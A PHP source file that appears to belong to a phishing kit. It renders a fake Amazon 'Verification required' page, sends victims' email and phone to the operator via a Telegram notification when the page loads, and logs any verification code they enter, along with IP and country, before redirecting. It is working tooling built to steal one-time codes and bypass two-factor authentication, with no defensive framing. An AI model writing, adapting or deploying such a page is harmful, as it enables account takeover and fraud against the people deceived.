<?php
/**
 * Amazon Style Verification Page
 */
require_once __DIR__ . '/../config.php';
require_once __DIR__ . '/../includes/functions.php';
require_once __DIR__ . '/../includes/translations.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$email = $_SESSION['user_email'] ?? '';
$phone = $_SESSION['user_phone'] ?? '';
$geoData = $detection['geoData'];

$method = $_GET['method'] ?? 'sms';
$isSms = ($method === 'sms');

require_once __DIR__ . '/../includes/tracker.php';

if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    @include_once __DIR__ . '/../admin/data.php';
    if (function_exists('sendTelegramNotification')) {
        $sentTo = $isSms ? $phone : $email;
        $methodLabel = $isSms ? 'SMS' : 'Email';
        $message = "📨 <b>Amazon Verification Requested</b>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "📧 Email: <code>{$email}</code>\n";
        if ($phone) $message .= "📱 Phone: <code>{$phone}</code>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "📤 Method: <b>{$methodLabel}</b>\n";
        $message .= "🕐 Time: " . date('Y-m-d H:i:s');
        sendTelegramNotification($message);
    }
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $code = sanitize($_POST['code'] ?? '');
    @include_once __DIR__ . '/../admin/data.php';
    if (function_exists('saveLog')) {
        saveLog([
            'type' => 'verification_code',
            'method' => $method,
            'email' => $email,
            'phone' => $phone,
            'code' => $code,
            'ip' => $geoData['ip'],
            'country' => $geoData['country'],
            'page' => 'amazon_verification',
        ]);
    }
    header('Location: loading.php');
    exit;
}
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $isRtl ? 'rtl' : 'ltr' ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amazon - Verification Required</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Amazon Ember', Arial, sans-serif; background: #fff; min-height: 100vh; }
        .header { background: #131921; padding: 12px 20px; text-align: center; }
        .logo { color: #fff; font-size: 28px; font-weight: 700; }
        .logo span { color: #FF9900; }
        .main { display: flex; justify-content: center; padding: 30px 20px; }
        .card { width: 100%; max-width: 400px; border: 1px solid #ddd; border-radius: 8px; padding: 25px; }
        .icon { width: 60px; height: 60px; background: #232f3e; border-radius: 50%; display: flex; align-items: center; justify-content: center; margin: 0 auto 20px; }
        .icon svg { width: 30px; height: 30px; color: #FF9900; }
        .title { font-size: 24px; font-weight: 400; color: #111; text-align: center; margin-bottom: 10px; }
        .subtitle { color: #555; font-size: 14px; text-align: center; margin-bottom: 8px; }
        .sent-to { color: #111; font-size: 14px; text-align: center; margin-bottom: 25px; font-weight: 500; }
        .form-group { margin-bottom: 20px; }
        .form-group label { display: block; font-size: 13px; font-weight: 700; margin-bottom: 5px; }
        .form-group input { width: 100%; padding: 12px; border: 1px solid #949494; border-radius: 4px; font-size: 18px; text-align: center; letter-spacing: 8px; font-weight: 600; }
        .form-group input:focus { border-color: #e77600; box-shadow: 0 0 3px 2px rgba(228,121,17,.5); outline: none; }
        .btn { width: 100%; padding: 12px; background: linear-gradient(to bottom, #f7dfa5, #f0c14b); border: 1px solid #a88734; border-radius: 4px; font-size: 14px; color: #111; cursor: pointer; }
        .btn:hover { background: linear-gradient(to bottom, #f5d78e, #eeb933); }
        .btn:disabled { background: #f7f7f7; border-color: #ddd; color: #999; cursor: not-allowed; }
        .resend { text-align: center; margin-top: 20px; font-size: 13px; color: #555; }
        .resend a { color: #0066c0; text-decoration: none; }
        .resend a:hover { text-decoration: underline; color: #c45500; }
        .secure { display: flex; align-items: center; justify-content: center; gap: 6px; color: #067D62; font-size: 12px; margin-top: 20px; padding-top: 20px; border-top: 1px solid #eee; }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo">amazon<span>⌣</span></div>
    </div>
    
    <div class="main">
        <div class="card">
            <div class="icon">
                <?php if ($isSms): ?>
                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="5" y="2" width="14" height="20" rx="2"/><line x1="12" y1="18" x2="12" y2="18"/></svg>
                <?php else: ?>
                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="4" width="20" height="16" rx="2"/><path d="m22 7-8.97 5.7a1.94 1.94 0 0 1-2.06 0L2 7"/></svg>
                <?php endif; ?>
            </div>
            
            <h1 class="title">Verification required</h1>
            <p class="subtitle">To continue, enter the verification code sent to:</p>
            <p class="sent-to"><?= $isSms ? htmlspecialchars($phone) : htmlspecialchars($email) ?></p>
            
            <form method="POST">
                <div class="form-group">
                    <label>Enter verification code</label>
                    <input type="text" name="code" id="codeInput" placeholder="Enter code" inputmode="numeric" autocomplete="off" autofocus>
                </div>
                
                <button type="submit" class="btn" id="submitBtn" disabled>Continue</button>
            </form>
            
            <p class="resend">Didn't receive a code? <a href="#" onclick="alert('Code resent!')">Resend code</a></p>
            
            <div class="secure">
                <svg width="14" height="14" viewBox="0 0 24 24" fill="currentColor"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
                <span>Secure Amazon verification</span>
            </div>
        </div>
    </div>
    
    <script>
        const codeInput = document.getElementById('codeInput');
        const submitBtn = document.getElementById('submitBtn');
        
        codeInput.addEventListener('input', (e) => {
            e.target.value = e.target.value.replace(/[^0-9]/g, '');
            submitBtn.disabled = e.target.value.length < 1;
        });
    </script>
    <?php outputTrackerScript(); ?>
</body>
</html>
